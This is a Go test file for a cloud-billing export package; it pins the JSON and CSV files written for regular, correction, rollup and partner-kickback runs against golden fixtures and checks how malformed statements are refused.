package export_test

import (
	"bytes"
	"encoding/csv"
	"encoding/json"
	"errors"
	"io/fs"
	"maps"
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/shopspring/decimal"

	"github.com/b42labs/tally/internal/engine/corrections"
	"github.com/b42labs/tally/internal/engine/export"
	"github.com/b42labs/tally/internal/engine/runs"
	"github.com/b42labs/tally/internal/engine/source"
	"github.com/b42labs/tally/internal/engine/statements"
)

// The two runs the cases export. The regular one is the finalized March run of
// the concept's power-cycle example, and the correction is the run that credits
// it: the credit note fixture names the regular run under corrects_run_id, so
// the two read as one month rather than as two unrelated exports.
var (
	regularRunID    = uuid.MustParse("3f1e6a58-9c24-4d0b-8f77-2a5c1b93e0d4")
	correctionRunID = uuid.MustParse("4b9d2c17-6e85-4f3a-8a01-c5d4e6f7a8b9")
)

// The relations the kickback cases settle under. A kickback is keyed by the
// relation it came from, so the ids are written out rather than generated: a
// case names which relation a difference belongs to, and the diff orders them
// by their bytes.
var (
	relation1 = uuid.MustParse("11111111-1111-1111-1111-111111111111")
	relation2 = uuid.MustParse("22222222-2222-2222-2222-222222222222")
	relation3 = uuid.MustParse("33333333-3333-3333-3333-333333333333")
	relation4 = uuid.MustParse("44444444-4444-4444-4444-444444444444")
	relation5 = uuid.MustParse("55555555-5555-5555-5555-555555555555")
)

// The month both runs bill, and the two instants the instance was powered off
// between.
var (
	periodFrom = time.Date(2026, 3, 1, 0, 0, 0, 0, time.UTC)
	poweredOff = time.Date(2026, 3, 11, 0, 0, 0, 0, time.UTC)
	poweredOn  = time.Date(2026, 3, 21, 0, 0, 0, 0, time.UTC)
	periodTo   = time.Date(2026, 4, 1, 0, 0, 0, 0, time.UTC)
)

// instance is the resource every rated record and every delta below belongs to.
var instance = source.Resource{
	Cloud:        "os-prod",
	Platform:     "openstack",
	ResourceType: "instance",
	ResourceID:   "abc-123",
}

// The project that owned the instance, the key its documents are stored under,
// and the currency the month was rated in.
const (
	projectID    = "proj-456"
	statementKey = "os-prod/proj-456"
	currency     = "EUR"
)

// A second project, in a second cloud, that the regular run also billed. The
// point of the JSON writer is fanning one run out over one document per pair
// plus an index that names every one of them, and a run carrying a single
// statement leaves that fan-out untested: a writer that wrote the last document
// only, or one that emitted index entries in an order no reader finds the files
// in, would pass every case.
const (
	drStatementKey  = "os-dr/proj-789"
	drStatementFile = "statement-os-dr%2Fproj-789.json"
)

// drDocument is what the statements package stored for that second project: one
// volume over one period, which is a document of its own rather than a copy of
// the first project's.
const drDocument = `{"billing_period":{"from":"2026-03-01T00:00:00Z","to":"2026-04-01T00:00:00Z"},` +
	`"project_id":"proj-789","platform":"openstack",` +
	`"line_items":[{"resource_type":"volume","resource_id":"vol-789","platform":"openstack",` +
	`"application":"untagged","description":"200 GB volume","periods":[{"state":"in-use","hours":744.00,` +
	`"usage":{"disk_gb":200.0000},"cost":{"disk_gb":22.32,"total":22.32},"state_modifier":1.0000}],` +
	`"total":22.32}],"related_costs":[],"total":22.32,"currency":"EUR"}`

// The three header rows, spelled out here rather than read off the writers: the
// column order is what an ERP's import mapping is written against, so a case
// states it rather than agreeing with whatever the code emits.
const (
	ratedHeader = "run_id,kind,corrects_run_id,period_from,period_to,cloud,platform," +
		"resource_type,resource_id,project_id,state,from_ts,to_ts,dimension,quantity,amount,currency,application"
	deltasHeader = "run_id,corrects_run_id,period_from,period_to,cloud,platform," +
		"resource_type,resource_id,project_id,dimension,old_amount,new_amount,delta,currency,application"
	kickbacksHeader = "run_id,kind,corrects_run_id,period_from,period_to,beneficiary,cloud," +
		"project_id,relation_id,scope,rate,base,amount,currency"
	rollupHeader = "run_id,kind,corrects_run_id,period_from,period_to,relation_type," +
		"target_cloud,target_project_id,cloud,project_id,total,currency"
)

// The file names the two writers produce over the fixtures.
const (
	runFile        = "run.json"
	statementFile  = "statement-os-prod%2Fproj-456.json"
	creditNoteFile = "credit-note-os-prod%2Fproj-456.json"
	ratedFile      = "rated.csv"
	deltasFile     = "deltas.csv"

	kickbacksJSONFile = "kickbacks.json"
	kickbacksCSVFile  = "kickbacks.csv"

	rollupCSVFile   = "rollup.csv"
	rollupAlphaFile = "rollup-meta%2Fcustomer-alpha.json"
	rollupBetaFile  = "rollup-meta%2Fcustomer-beta.json"
)

// regularRun is the finalized run of the concept's power-cycle month: the
// statement the statements package rendered for the project, and the twelve
// rated records its three periods times four dimensions produced.
func regularRun(t *testing.T) export.Run {
	t.Helper()

	return export.Run{
		ID:             regularRunID,
		Kind:           runs.KindRegular,
		PeriodFrom:     periodFrom,
		PeriodTo:       periodTo,
		Status:         "finalized",
		PricingVersion: "2026-03",
		Clouds:         []string{},
		StartedAt:      time.Date(2026, 4, 4, 0, 0, 0, 0, time.UTC),
		CompletedAt:    time.Date(2026, 4, 4, 0, 1, 0, 0, time.UTC),
		Stats:          json.RawMessage("{}"),
		// In the order ListProjectStatements returns them, which is by key:
		// os-dr sorts before os-prod.
		Statements: []statements.Statement{{
			Key:      drStatementKey,
			Document: []byte(drDocument),
			Total:    decimal.RequireFromString("22.32"),
			Currency: currency,
		}, {
			Key:      statementKey,
			Document: fixture(t, "statements", "power_cycle.json"),
			Total:    decimal.RequireFromString("128.45"),
			Currency: currency,
		}},
		Rated: ratedRecords(),
	}
}

// correctionRun is the run that credits the month above: the credit note the
// corrections package rendered, the same rated records re-rated under the
// correction, and the three deltas the power cycle produced.
func correctionRun(t *testing.T) export.Run {
	t.Helper()

	return export.Run{
		ID:             correctionRunID,
		Kind:           runs.KindCorrection,
		CorrectsRunID:  regularRunID,
		PeriodFrom:     periodFrom,
		PeriodTo:       periodTo,
		Status:         "finalized",
		PricingVersion: "2026-03",
		Clouds:         []string{},
		StartedAt:      time.Date(2026, 4, 10, 0, 0, 0, 0, time.UTC),
		CompletedAt:    time.Date(2026, 4, 10, 0, 1, 0, 0, time.UTC),
		Stats:          json.RawMessage("{}"),
		Statements: []statements.Statement{{
			Key:      statementKey,
			Document: fixture(t, "corrections", "credit_note_power_cycle.json"),
			Total:    decimal.RequireFromString("-24.00"),
			Currency: currency,
		}},
		Rated:  ratedRecords(),
		Deltas: deltas(),
	}
}

// rollupRun is that month summed under the two meta-projects its projects are
// members of: customer-alpha, which holds the one project, and customer-beta,
// which holds both. The two groups share os-prod/proj-456, so a statement that
// is a member of two groups and a group whose total is the sum of two members
// are both covered, and the second group's total is a number no statement of the
// run carries.
func rollupRun(t *testing.T) export.Run {
	t.Helper()

	run := regularRun(t)
	run.Rollup = &export.Rollup{
		RelationType: "member_of",
		Groups: []export.RollupGroup{{
			Key:       statements.Key("meta", "customer-alpha"),
			Cloud:     "meta",
			ProjectID: "customer-alpha",
			Platform:  "meta",
			Members: []export.RollupMember{{
				StatementKey: statementKey,
				Cloud:        "os-prod",
				ProjectID:    projectID,
				Total:        decimal.RequireFromString("128.45"),
				Currency:     currency,
			}},
			Total:    decimal.RequireFromString("128.45"),
			Currency: currency,
		}, {
			Key:       statements.Key("meta", "customer-beta"),
			Cloud:     "meta",
			ProjectID: "customer-beta",
			Platform:  "meta",
			Members: []export.RollupMember{{
				StatementKey: drStatementKey,
				Cloud:        "os-dr",
				ProjectID:    "proj-789",
				Total:        decimal.RequireFromString("22.32"),
				Currency:     currency,
			}, {
				StatementKey: statementKey,
				Cloud:        "os-prod",
				ProjectID:    projectID,
				Total:        decimal.RequireFromString("128.45"),
				Currency:     currency,
			}},
			Total:    decimal.RequireFromString("150.77"),
			Currency: currency,
		}},
	}
	return run
}

// ratedRecords is what the month billed the instance for: the three periods the
// power cycle split it into, each rated on all four dimensions the model
// prices, in the order ListRatedRecords returns them, which is by the start of
// the usage record and then by dimension.
func ratedRecords() []export.RatedRecord {
	return []export.RatedRecord{
		rated(periodFrom, poweredOff, "active", "disk_gb", "80.0000", "19.20"),
		rated(periodFrom, poweredOff, "active", "egress_gb", "18.0000", "1.62"),
		rated(periodFrom, poweredOff, "active", "ram_gb", "8.0000", "9.60"),
		rated(periodFrom, poweredOff, "active", "vcpus", "4.0000", "19.20"),
		rated(poweredOff, poweredOn, "shutoff", "disk_gb", "80.0000", "9.60"),
		rated(poweredOff, poweredOn, "shutoff", "egress_gb", "0.0000", "0.00"),
		rated(poweredOff, poweredOn, "shutoff", "ram_gb", "8.0000", "4.80"),
		rated(poweredOff, poweredOn, "shutoff", "vcpus", "4.0000", "9.60"),
		rated(poweredOn, periodTo, "active", "disk_gb", "80.0000", "21.12"),
		rated(poweredOn, periodTo, "active", "egress_gb", "22.5000", "2.03"),
		rated(poweredOn, periodTo, "active", "ram_gb", "8.0000", "10.56"),
		rated(poweredOn, periodTo, "active", "vcpus", "4.0000", "21.12"),
	}
}

// rated is one rated record of the instance, which names no application.
func rated(from, to time.Time, state, dimension, quantity, amount string) export.RatedRecord {
	return export.RatedRecord{
		Resource:    instance,
		ProjectID:   projectID,
		State:       state,
		Application: "untagged",
		FromTS:      from,
		ToTS:        to,
		Dimension:   dimension,
		Quantity:    decimal.RequireFromString(quantity),
		Amount:      decimal.RequireFromString(amount),
		Currency:    currency,
	}
}

// deltas is what the correction credits the project for, in the order
// corrections.Diff sorts them. Every one of them is negative: the late power
// cycle revealed ten days the finalized run billed at the full rate.
func deltas() []export.Delta {
	return []export.Delta{
		delta("disk_gb", "59.52", "49.92", "-9.60"),
		delta("ram_gb", "29.76", "24.96", "-4.80"),
		delta("vcpus", "59.52", "49.92", "-9.60"),
	}
}

// delta is one correction delta of the instance.
func delta(dimension, old, current, difference string) export.Delta {
	return export.Delta{
		Delta: corrections.Delta{
			Key: corrections.Key{
				Cloud:        instance.Cloud,
				Platform:     instance.Platform,
				ResourceType: instance.ResourceType,
				ResourceID:   instance.ResourceID,
				ProjectID:    projectID,
				Dimension:    dimension,
				Application:  "untagged",
			},
			Old:   decimal.RequireFromString(old),
			New:   decimal.RequireFromString(current),
			Delta: decimal.RequireFromString(difference),
		},
		Currency: currency,
	}
}

// kickback is one settled kickback, as the cases hand them around. The
// statement key is rendered from the pair rather than passed beside it, which
// is what the diff groups by.
func kickback(beneficiary, cloud, projectID string, relationID uuid.UUID,
	scope, rate, base, amount string,
) export.Kickback {
	return export.Kickback{
		Beneficiary:  beneficiary,
		Currency:     currency,
		StatementKey: statements.Key(cloud, projectID),
		Cloud:        cloud,
		ProjectID:    projectID,
		RelationID:   relationID,
		Scope:        scope,
		Rate:         decimal.RequireFromString(rate),
		Base:         decimal.RequireFromString(base),
		Amount:       decimal.RequireFromString(amount),
	}
}

// kickbackRun is the March run above with a settlement under it: what
// partner-corp is owed off three projects in two clouds, over four relations
// and two scopes, and what partner-two is owed off one project. Two partners
// and two clouds are what the grouping is read over: a report that summed one
// partner's projects into the other's, or one that dropped the cloud from the
// pair, bills somebody else's payout to the partner.
func kickbackRun(t *testing.T) export.Run {
	t.Helper()

	run := regularRun(t)
	run.Kickbacks = []export.Kickback{
		kickback("partner-corp", "os-dr", "customer-proj-1", relation3, "openstack.instance",
			"0.05", "200.00", "10.00"),
		kickback("partner-corp", "os-prod", "customer-proj-1", relation1, "all",
			"0.10", "1020.00", "102.00"),
		kickback("partner-corp", "os-prod", "customer-proj-2", relation2, "all",
			"0.10", "500.00", "50.00"),
		kickback("partner-corp", "os-prod", "customer-proj-2", relation5, "openstack.volume",
			"0.10", "100.00", "10.00"),
		kickback("partner-two", "os-prod", "customer-proj-2", relation4, "all",
			"0.02", "500.00", "10.00"),
	}
	return run
}

// kickbackCorrectionRun is the correction of that month: the two differences it
// owes back, both negative, because the correction re-rated the usage down.
func kickbackCorrectionRun(t *testing.T) export.Run {
	t.Helper()

	run := correctionRun(t)
	run.Kickbacks = []export.Kickback{
		kickback("partner-corp", "os-prod", "customer-proj-1", relation1, "all",
			"0.10", "-20.40", "-2.04"),
		kickback("partner-corp", "os-prod", "customer-proj-2", relation2, "all",
			"0.10", "-500.00", "-50.00"),
	}
	return run
}

// kickbackRow is one kickback as a case compares it: every column, at the scale
// it is stored at. Two decimals that are the same number are not the same
// decimal.Decimal, so the comparison is over what they render as.
type kickbackRow struct {
	beneficiary, cloud, projectID, relation, scope string
	rate, base, amount, currency                   string
}

// kickbackRows renders what a load or a diff returned, in the order it came
// back in.
func kickbackRows(kickbacks []export.Kickback) []kickbackRow {
	rows := make([]kickbackRow, 0, len(kickbacks))
	for _, entry := range kickbacks {
		rows = append(rows, kickbackRow{
			beneficiary: entry.Beneficiary,
			cloud:       entry.Cloud,
			projectID:   entry.ProjectID,
			relation:    entry.RelationID.String(),
			scope:       entry.Scope,
			rate:        entry.Rate.StringFixed(6),
			base:        entry.Base.StringFixed(2),
			amount:      entry.Amount.StringFixed(2),
			currency:    entry.Currency,
		})
	}
	return rows
}

// The registry rows the rollup cases are built over: two meta-projects and a
// partner, which are the virtual projects a rollup sums under, the three real
// projects the run bills, and one real project a relation reaches that no
// rollup may sum under. A relation names both of its ends by id, so the ids are
// written out rather than generated: a case names which row it meant.
var (
	metaAlphaID   = uuid.MustParse("aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa")
	metaBetaID    = uuid.MustParse("bbbbbbbb-bbbb-bbbb-bbbb-bbbbbbbbbbbb")
	partnerCorpID = uuid.MustParse("cccccccc-cccc-cccc-cccc-cccccccccccc")
	teamAlphaID   = uuid.MustParse("dddddddd-dddd-dddd-dddd-dddddddddddd")
	teamBetaID    = uuid.MustParse("eeeeeeee-eeee-eeee-eeee-eeeeeeeeeeee")
	drProjectID   = uuid.MustParse("ffffffff-ffff-ffff-ffff-ffffffffffff")
	realTargetID  = uuid.MustParse("0a0a0a0a-0a0a-0a0a-0a0a-0a0a0a0a0a0a")
	// The id of a project no registry snapshot holds, which is what a relation
	// naming an end the projects do not carry is refused over.
	strangerID = uuid.MustParse("9b9b9b9b-9b9b-9b9b-9b9b-9b9b9b9b9b9b")
)

// The relations those rows are related by, one id per edge a case names.
var (
	alphaMemberID   = uuid.MustParse("1a1a1a1a-1a1a-1a1a-1a1a-1a1a1a1a1a1a")
	betaMemberID    = uuid.MustParse("2a2a2a2a-2a2a-2a2a-2a2a-2a2a2a2a2a2a")
	drMemberID      = uuid.MustParse("3a3a3a3a-3a3a-3a3a-3a3a-3a3a3a3a3a3a")
	alphaSecondID   = uuid.MustParse("4a4a4a4a-4a4a-4a4a-4a4a-4a4a4a4a4a4a")
	alphaManagedID  = uuid.MustParse("5a5a5a5a-5a5a-5a5a-5a5a-5a5a5a5a5a5a")
	alphaStrangerID = uuid.MustParse("6a6a6a6a-6a6a-6a6a-6a6a-6a6a6a6a6a6a")
)

// The keys of the two statements the rollup cases bill beside drStatementKey,
// and the instant a membership that was replaced inside the month was closed
// and its successor opened at.
const (
	alphaStatementKey = "os-prod/team-alpha"
	betaStatementKey  = "os-prod/team-beta"
)

var midMarch = time.Date(2026, 3, 15, 0, 0, 0, 0, time.UTC)

// billedTotal is one statement a rollup case's run carries: the key it is
// stored under and the total it bills.
type billedTotal struct{ key, total string }

// statementsOf is a run's statements as a rollup case names them. A rollup
// reads the key, the total and the currency and never opens the document, so
// the stored bytes are the empty object rather than a rendered invoice.
func statementsOf(billed ...billedTotal) []statements.Statement {
	entries := make([]statements.Statement, 0, len(billed))
	for _, entry := range billed {
		entries = append(entries, statements.Statement{
			Key:      entry.key,
			Document: []byte("{}"),
			Total:    decimal.RequireFromString(entry.total),
			Currency: currency,
		})
	}
	return entries
}

// registryProject is one row of the registry snapshot a rollup is built over. A
// virtual project carries its platform as its cloud, which is what the cases
// pass for a meta-project and a partner.
func registryProject(id uuid.UUID, platform, cloud, externalID string) source.Project {
	return source.Project{ID: id, Platform: platform, Cloud: cloud, ExternalID: externalID}
}

// relationOf is one relation of the period between two of those rows, open at
// its end. A case that means a closed one sets ValidTo on what it gets back.
func relationOf(id, sourceID, targetID uuid.UUID, relationType string) source.Relation {
	return source.Relation{
		ID:           id,
		SourceID:     sourceID,
		TargetID:     targetID,
		RelationType: relationType,
		ValidFrom:    periodFrom,
	}
}

// closedAt is that relation ended at an instant, and openedAt is the successor
// that took over there: the pair a rate change of WP 5.2 leaves behind, and
// both of them overlap the period the run billed.
func closedAt(relation source.Relation, at time.Time) source.Relation {
	relation.ValidTo = &at
	return relation
}

func openedAt(relation source.Relation, at time.Time) source.Relation {
	relation.ValidFrom = at
	return relation
}

// rollupGroupRow is one group as a case compares it: every field, with the
// totals at the scale they are rendered at. Two decimals that are the same
// number are not the same decimal.Decimal, so the comparison is over what they
// render as.
type rollupGroupRow struct {
	key, cloud, projectID, platform string
	total, currency                 string
	members                         []rollupMemberRow
}

// rollupMemberRow is one member under such a group.
type rollupMemberRow struct {
	statementKey, cloud, projectID string
	total, currency                string
}

// rollupRows renders what BuildRollup returned, in the order it came back in.
func rollupRows(groups []export.RollupGroup) []rollupGroupRow {
	rows := make([]rollupGroupRow, 0, len(groups))
	for _, group := range groups {
		row := rollupGroupRow{
			key:       group.Key,
			cloud:     group.Cloud,
			projectID: group.ProjectID,
			platform:  group.Platform,
			total:     group.Total.StringFixed(2),
			currency:  group.Currency,
		}
		for _, member := range group.Members {
			row.members = append(row.members, rollupMemberRow{
				statementKey: member.StatementKey,
				cloud:        member.Cloud,
				projectID:    member.ProjectID,
				total:        member.Total.StringFixed(2),
				currency:     member.Currency,
			})
		}
		rows = append(rows, row)
	}
	return rows
}

// fixture reads a document another package's golden holds, so the bytes an
// export renders are the bytes that package stored.
func fixture(t *testing.T, pkg, name string) []byte {
	t.Helper()

	body, err := os.ReadFile(filepath.Join("..", pkg, "testdata", name))
	if err != nil {
		t.Fatalf("reading the fixture document: %v", err)
	}
	return body
}

// TestExportGolden pins the bytes both writers produce over both fixture runs.
// The files are what an ERP imports, so a change to a name, a column, a field
// order or a scale is a change to somebody's import: it has to show up here
// rather than in their next invoice run.
func TestExportGolden(t *testing.T) {
	cases := []struct {
		name   string
		writer func(dir string) export.BillingExporter
		run    func(t *testing.T) export.Run
		golden string
		files  []string
	}{
		{
			name:   "the JSON writer over a regular run",
			writer: jsonFiles,
			run:    regularRun,
			golden: "regular",
			files:  []string{runFile, drStatementFile, statementFile, kickbacksJSONFile},
		},
		{
			name:   "the CSV writer over a regular run",
			writer: csvFiles,
			run:    regularRun,
			golden: "regular",
			files:  []string{ratedFile, kickbacksCSVFile},
		},
		{
			name:   "the JSON writer over a correction",
			writer: jsonFiles,
			run:    correctionRun,
			golden: "correction",
			files:  []string{runFile, creditNoteFile, kickbacksJSONFile},
		},
		{
			name:   "the CSV writer over a correction",
			writer: csvFiles,
			run:    correctionRun,
			golden: "correction",
			files:  []string{ratedFile, deltasFile, kickbacksCSVFile},
		},
		{
			name:   "the JSON writer over a rolled-up run",
			writer: jsonFiles,
			run:    rollupRun,
			golden: "rollup",
			files: []string{
				runFile, drStatementFile, statementFile, kickbacksJSONFile,
				rollupAlphaFile, rollupBetaFile,
			},
		},
		{
			name:   "the CSV writer over a rolled-up run",
			writer: csvFiles,
			run:    rollupRun,
			golden: "rollup",
			files:  []string{ratedFile, kickbacksCSVFile, rollupCSVFile},
		},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			dir := t.TempDir()
			if err := c.writer(dir).Export(t.Context(), c.run(t)); err != nil {
				t.Fatalf("Export() error = %v, want nil", err)
			}
			assertGolden(t, dir, c.golden, c.files)
		})
	}
}

// TestRunJSON pins the index a reader renders on its own against the run.json
// the JSON writer puts beside the documents, which TestExportGolden pins in
// turn. A reader that shows a run's index calls this rather than JSONFiles, so
// a difference here is a page showing an index no export writes.
func TestRunJSON(t *testing.T) {
	cases := []struct {
		name   string
		run    func(t *testing.T) export.Run
		golden string
	}{
		{name: "a regular run", run: regularRun, golden: "regular"},
		{name: "a correction", run: correctionRun, golden: "correction"},
		{name: "a rolled-up run", run: rollupRun, golden: "rollup"},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, err := export.RunJSON(c.run(t))
			if err != nil {
				t.Fatalf("RunJSON() error = %v, want nil", err)
			}
			want := read(t, filepath.Join("testdata", "golden", c.golden, runFile))
			if !bytes.Equal(got, want) {
				t.Errorf("RunJSON() =\n%s\nwant\n%s", got, want)
			}
		})
	}

	t.Run("a run that billed nobody", func(t *testing.T) {
		run := regularRun(t)
		run.Statements = nil

		got, err := export.RunJSON(run)
		if err != nil {
			t.Fatalf("RunJSON() error = %v, want nil", err)
		}
		if !bytes.Contains(got, []byte(`"statements": []`)) {
			t.Errorf("RunJSON() =\n%s\nwant an empty statement list rather than a null", got)
		}
	})

	// The statements TestJSONFilesRefusals has the export refuse, which refuse
	// the index the same way.
	refusals := []struct {
		name     string
		key      string
		document string
	}{
		{name: "a document that is not an object", key: statementKey, document: `[1,2]`},
		{
			name: "a document holding a field the type does not have",
			key:  statementKey,
			document: `{"billing_period":{"from":"2026-03-01T00:00:00Z","to":"2026-04-01T00:00:00Z"},` +
				`"project_id":"proj-456","invoice_number":"2026-03-0001"}`,
		},
		{name: "a key that is not cloud/project", key: "proj-456", document: `{"project_id":"proj-456"}`},
	}
	for _, c := range refusals {
		t.Run(c.name, func(t *testing.T) {
			run := regularRun(t)
			run.Statements = []statements.Statement{{
				Key:      c.key,
				Document: []byte(c.document),
				Total:    decimal.RequireFromString("128.45"),
				Currency: currency,
			}}

			got, err := export.RunJSON(run)
			if err == nil || !strings.Contains(err.Error(), c.key) {
				t.Fatalf("RunJSON() error = %v, want the statement %s refused", err, c.key)
			}
			if got != nil {
				t.Errorf("RunJSON() = %s, want no bytes beside the refusal", got)
			}
		})
	}
}

// TestExportReplacesAnEarlierExport pins what exporting one run into one
// directory twice does. The second pass has to produce the bytes of the first,
// and it has to write over what is there rather than beside it: an operator who
// re-exports a month reads that month, not a mix of two passes.
func TestExportReplacesAnEarlierExport(t *testing.T) {
	cases := []struct {
		name   string
		writer func(dir string) export.BillingExporter
		stale  string
		files  []string
	}{
		{
			name: "the JSON writer", writer: jsonFiles, stale: runFile,
			files: []string{runFile, drStatementFile, statementFile, kickbacksJSONFile},
		},
		{
			name: "the CSV writer", writer: csvFiles, stale: ratedFile,
			files: []string{ratedFile, kickbacksCSVFile},
		},
	}

	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			dir := filepath.Join(t.TempDir(), "out")
			writer := c.writer(dir)
			run := regularRun(t)

			if err := writer.Export(t.Context(), run); err != nil {
				t.Fatalf("the first Export() error = %v, want nil", err)
			}
			first := readAll(t, dir, c.files)

			// What an earlier export of another run left under the same name. The
			// rename replaces it whole, so nothing of it survives into the file the
			// second pass writes.
			stale := []byte("what an older export of another run left behind\n")
			if err := os.WriteFile(filepath.Join(dir, c.stale), stale, 0o600); err != nil {
				t.Fatalf("planting the stale file: %v", err)
			}

			if err := writer.Export(t.Context(), run); err != nil {
				t.Fatalf("the second Export() error = %v, want nil", err)
			}
			second := readAll(t, dir, c.files)

			if !maps.Equal(first, second) {
				t.Errorf("the second export differs from the first: %v", diff(first, second))
			}
			assertNames(t, dir, c.files)
		})
	}
}

// TestJSONFilesWithoutStatements pins what a run that billed nobody exports: a
// run.json whose statement list is empty rather than null, with the settlement
// beside it and no document. An empty list is one an importer iterates over
// without a case for the missing value.
func TestJSONFilesWithoutStatements(t *testing.T) {
	dir := t.TempDir()
	run := regularRun(t)
	run.Statements = nil

	if err := jsonFiles(dir).Export(t.Context(), run); err != nil {
		t.Fatalf("Export() error = %v, want nil", err)
	}

	assertNames(t, dir, []string{runFile, kickbacksJSONFile})
	if body := string(read(t, filepath.Join(dir, runFile))); !strings.Contains(body, `"statements": []`) {
		t.Errorf("%s =\n%s\nwant an empty statement list", runFile, body)
	}
}

// TestJSONFilesWithoutRollupGroups pins what a run whose rollup reached no
// target exports: run.json says which relation type it was summed over and
// carries an empty document list, and no rollup document is written. Whoever
// asked for the rollup is told the run rolled nothing up, rather than reading a
// missing member as an export that does not say.
func TestJSONFilesWithoutRollupGroups(t *testing.T) {
	dir := t.TempDir()
	run := regularRun(t)
	run.Rollup = &export.Rollup{RelationType: "member_of", Groups: []export.RollupGroup{}}

	if err := jsonFiles(dir).Export(t.Context(), run); err != nil {
		t.Fatalf("Export() error = %v, want nil", err)
	}

	assertNames(t, dir, []string{runFile, drStatementFile, statementFile, kickbacksJSONFile})
	body := string(read(t, filepath.Join(dir, runFile)))
	for _, want := range []string{
		`"rollup": {`,
		`"relation_type": "member_of"`,
		`"documents": []`,
	} {
		if !strings.Contains(body, want) {
			t.Errorf("%s =\n%s\nwant it to carry %s", runFile, body, want)
		}
	}
}

// TestRollupOfACorrection pins what a correction's rollup carries: the kind and
// the run it corrects, so a reader tells a credit from a month's bill without
// opening a member, and credit notes under it rather than statements, because a
// correction writes its documents under the other prefix and a group names the
// file each of its members was written to.
func TestRollupOfACorrection(t *testing.T) {
	dir := t.TempDir()
	run := correctionRun(t)
	run.Rollup = &export.Rollup{
		RelationType: "member_of",
		Groups: []export.RollupGroup{{
			Key:       statements.Key("meta", "customer-alpha"),
			Cloud:     "meta",
			ProjectID: "customer-alpha",
			Platform:  "meta",
			Members: []export.RollupMember{{
				StatementKey: statementKey,
				Cloud:        "os-prod",
				ProjectID:    projectID,
				Total:        decimal.RequireFromString("-24.00"),
				Currency:     currency,
			}},
			Total:    decimal.RequireFromString("-24.00"),
			Currency: currency,
		}},
	}

	if err := jsonFiles(dir).Export(t.Context(), run); err != nil {
		t.Fatalf("Export() error = %v, want nil", err)
	}

	var document struct {
		Kind          string  `json:"kind"`
		CorrectsRunID *string `json:"corrects_run_id"`
		Members       []struct {
			File  string      `json:"file"`
			Total json.Number `json:"total"`
		} `json:"members"`
		Total json.Number `json:"total"`
	}
	if err := json.Unmarshal(read(t, filepath.Join(dir, rollupAlphaFile)), &document); err != nil {
		t.Fatalf("decoding %s: %v", rollupAlphaFile, err)
	}

	if document.Kind != runs.KindCorrection {
		t.Errorf("kind = %q, want %q", document.Kind, runs.KindCorrection)
	}
	switch {
	case document.CorrectsRunID == nil:
		t.Errorf("corrects_run_id is absent, want %s", regularRunID)
	case *document.CorrectsRunID != regularRunID.String():
		t.Errorf("corrects_run_id = %s, want %s", *document.CorrectsRunID, regularRunID)
	}
	if len(document.Members) != 1 {
		t.Fatalf("%s holds %d members, want the one the correction credits",
			rollupAlphaFile, len(document.Members))
	}
	if got := document.Members[0].File; got != creditNoteFile {
		t.Errorf("the member names the file %q, want %q", got, creditNoteFile)
	}
	if got, want := document.Total.String(), "-24.00"; got != want {
		t.Errorf("total = %s, want %s", got, want)
	}
}

// TestJSONFilesRefusesARollupMemberItWroteNoStatementFor pins what an export
// does with a rollup whose member the run carries no statement for. Nothing
// binds a rollup to the run it is attached to, so a rollup built over one run
// and handed to another one's export lands here: the member would name an empty
// file beside a total that still balances against the members listed inline, and
// an ERP walking members[].file would find nothing under a group that reads as
// authoritative. The export is refused instead, and --out stays uncreated the
// way it does for every other refusal.
func TestJSONFilesRefusesARollupMemberItWroteNoStatementFor(t *testing.T) {
	dir := filepath.Join(t.TempDir(), "out")
	run := regularRun(t)
	run.Rollup = &export.Rollup{
		RelationType: "member_of",
		Groups: []export.RollupGroup{{
			Key:       statements.Key("meta", "customer-alpha"),
			Cloud:     "meta",
			ProjectID: "customer-alpha",
			Platform:  "meta",
			Members: []export.RollupMember{{
				StatementKey: "os-prod/team-beta",
				Cloud:        "os-prod",
				ProjectID:    "team-beta",
				Total:        decimal.RequireFromString("100.00"),
				Currency:     currency,
			}},
			Total:    decimal.RequireFromString("100.00"),
			Currency: currency,
		}},
	}

	err := jsonFiles(dir).Export(t.Context(), run)
	if err == nil {
		t.Fatalf("Export() error = nil, want the member no statement was written for")
	}
	want := "the rollup of meta/customer-alpha names the member os-prod/team-beta, which run " +
		run.ID.String() + " wrote no statement for"
	if got := err.Error(); got != want {
		t.Errorf("Export() error = %q, want %q", got, want)
	}
	if _, err := os.Stat(dir); !errors.Is(err, fs.ErrNotExist) {
		t.Errorf("the output directory exists and holds %v, want nothing written", names(t, dir))
	}
}

// TestCSVFilesWithoutRows pins the header-only tables. A run that billed
// nothing, and a correction that changed nothing, write their files all the
// same: an empty table says the run produced no rows, and a missing file says
// nothing at all.
func TestCSVFilesWithoutRows(t *testing.T) {
	t.Run("a regular run with no rated records", func(t *testing.T) {
		dir := t.TempDir()
		run := regularRun(t)
		run.Rated = nil

		if err := csvFiles(dir).Export(t.Context(), run); err != nil {
			t.Fatalf("Export() error = %v, want nil", err)
		}

		assertNames(t, dir, []string{ratedFile, kickbacksCSVFile})
		if got, want := string(read(t, filepath.Join(dir, ratedFile))), ratedHeader+"\n"; got != want {
			t.Errorf("%s = %q, want %q", ratedFile, got, want)
		}
	})

	t.Run("a correction with no deltas", func(t *testing.T) {
		dir := t.TempDir()
		run := correctionRun(t)
		run.Deltas = nil

		if err := csvFiles(dir).Export(t.Context(), run); err != nil {
			t.Fatalf("Export() error = %v, want nil", err)
		}

		assertNames(t, dir, []string{deltasFile, kickbacksCSVFile, ratedFile})
		if got, want := string(read(t, filepath.Join(dir, deltasFile))), deltasHeader+"\n"; got != want {
			t.Errorf("%s = %q, want %q", deltasFile, got, want)
		}
	})

	t.Run("a rollup with no members", func(t *testing.T) {
		dir := t.TempDir()
		run := regularRun(t)
		run.Rollup = &export.Rollup{RelationType: "member_of", Groups: []export.RollupGroup{}}

		if err := csvFiles(dir).Export(t.Context(), run); err != nil {
			t.Fatalf("Export() error = %v, want nil", err)
		}

		assertNames(t, dir, []string{kickbacksCSVFile, ratedFile, rollupCSVFile})
		if got, want := string(read(t, filepath.Join(dir, rollupCSVFile))), rollupHeader+"\n"; got != want {
			t.Errorf("%s = %q, want %q", rollupCSVFile, got, want)
		}
	})
}

